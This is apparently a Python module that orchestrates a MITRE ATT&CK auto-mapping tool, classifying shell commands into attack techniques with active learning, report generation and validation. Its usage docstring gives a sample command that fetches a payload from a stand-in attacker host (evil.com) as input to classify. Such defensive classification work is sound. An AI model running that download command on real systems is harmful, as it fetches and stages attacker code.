"""
AutoMapper - Main Orchestrator
Coordinates parsing, classification, report generation, active learning, and validation.
"""

from typing import Dict, List, Optional, Any
from pathlib import Path

from .parser import CommandParser, ParsedCommand
from .classifier import TechniqueClassifier, TechniqueMapping
from .report_generator import ReportGenerator
from .synthetic_generator import SyntheticScenarioGenerator
from .active_learner import ActiveLearner
from .validator import Validator


class AutoMapper:
    """
    Main orchestrator for the MITRE ATT&CK Auto-Mapper system.

    Usage:
        mapper = AutoMapper(domain="ics", active_learning=True)
        result = mapper.map_command("wget http://evil.com/payload.sh", context={...})
        report = mapper.generate_report(result, format="json-ld")
    """

    def __init__(
        self,
        domain: str = "enterprise",
        mappings_dir: str = "mappings",
        active_learning: bool = True,
        confidence_threshold: float = 0.75,
        feedback_db_path: str = "data/feedback_db.json"
    ):
        self.domain = domain
        self.parser = CommandParser()
        self.classifier = TechniqueClassifier(
            mappings_dir=mappings_dir,
            domain=domain
        )
        self.report_generator = ReportGenerator()
        self.synthetic_generator = SyntheticScenarioGenerator()

        self.active_learning = active_learning
        self.active_learner = None
        if active_learning:
            self.active_learner = ActiveLearner(
                classifier=self.classifier,
                feedback_db_path=feedback_db_path,
                confidence_threshold=confidence_threshold
            )

        self.confidence_threshold = confidence_threshold

    def map_command(
        self,
        command: str,
        context: Optional[Dict[str, Any]] = None
    ) -> Dict[str, Any]:
        """
        Parse and map a command to MITRE ATT&CK techniques.

        Args:
            command: Raw command string
            context: Execution context dict

        Returns:
            Dict with mappings, confidence scores, and metadata
        """
        # Parse command
        parsed = self.parser.parse(command, context or {})

        # Classify
        mappings = self.classifier.classify(parsed)

        # Apply active learning calibration if enabled
        if self.active_learner:
            for mapping in mappings:
                mapping.confidence = self.active_learner.calibrate_confidence(
                    mapping.technique_id,
                    mapping.confidence
                )

        # Check if feedback should be requested
        needs_feedback = False
        if self.active_learner and mappings:
            needs_feedback = self.active_learner.should_request_feedback(mappings[0])

        return {
            "command": command,
            "context": context,
            "parsed": parsed,
            "mappings": mappings,
            "needs_feedback": needs_feedback,
            "domain": self.domain,
        }

    def provide_feedback(
        self,
        command: str,
        context: Dict[str, Any],
        predicted_technique: str,
        predicted_confidence: float,
        human_correction: str,
        analyst_id: str = "anonymous",
        notes: str = ""
    ):
        """Provide human feedback to improve the classifier."""
        if not self.active_learner:
            raise RuntimeError("Active learning is not enabled.")

        return self.active_learner.add_feedback(
            command=command,
            context=context,
            predicted_technique=predicted_technique,
            predicted_confidence=predicted_confidence,
            human_correction=human_correction,
            analyst_id=analyst_id,
            notes=notes
        )

    def generate_report(
        self,
        mapping_result: Dict[str, Any],
        format: str = "json-ld",
        title: str = "MITRE ATT&CK Auto-Mapper Report"
    ) -> Any:
        """
        Generate a report from mapping results.

        Args:
            mapping_result: Result from map_command()
            format: "json-ld", "navigator", or "markdown"
            title: Report title

        Returns:
            Report in requested format
        """
        mappings = mapping_result.get("mappings", [])

        if format == "json-ld":
            return self.report_generator.generate_json_ld(
                mappings=mappings,
                title=title
            )
        elif format == "navigator":
            return self.report_generator.generate_navigator_layer(
                mappings=mappings,
                layer_name=title,
                domain=self.domain
            )
        elif format == "markdown":
            return self.report_generator.generate_markdown(
                mappings=mappings,
                title=title
            )
        else:
            raise ValueError(f"Unknown format: {format}")

    def save_report(
        self,
        report: Any,
        filename: str,
        format: str = "json"
    ) -> Path:
        """Save a report to disk."""
        return self.report_generator.save_report(report, filename, format)

    def generate_synthetic_data(
        self,
        technique_id: str,
        tactic: str,
        num_variants: int = 50
    ) -> List[Any]:
        """
        Generate synthetic training data for a technique.

        Paper DNA from Paper #10 (ATT&CK Applications):
        Attack scenario generation for rare techniques.
        """
        return self.synthetic_generator.generate_scenario(
            technique_id=technique_id,
            tactic=tactic,
            domain=self.domain,
            num_variants=num_variants
        )

    def validate(
        self,
        predictions: List[Dict[str, Any]],
        ground_truth_path: str,
        output_dir: Optional[str] = None
    ) -> Any:
        """
        Validate predictions against ground truth.

        Paper DNA from Paper #2 (ATT&CK Survey):
        Validation methodology with per-technique metrics.
        """
        validator = Validator(ground_truth_path)
        return validator.validate(predictions, output_dir)

    def get_feedback_summary(self) -> Optional[Dict[str, Any]]:
        """Get summary of active learning feedback."""
        if not self.active_learner:
            return None
        return self.active_learner.get_correction_summary()
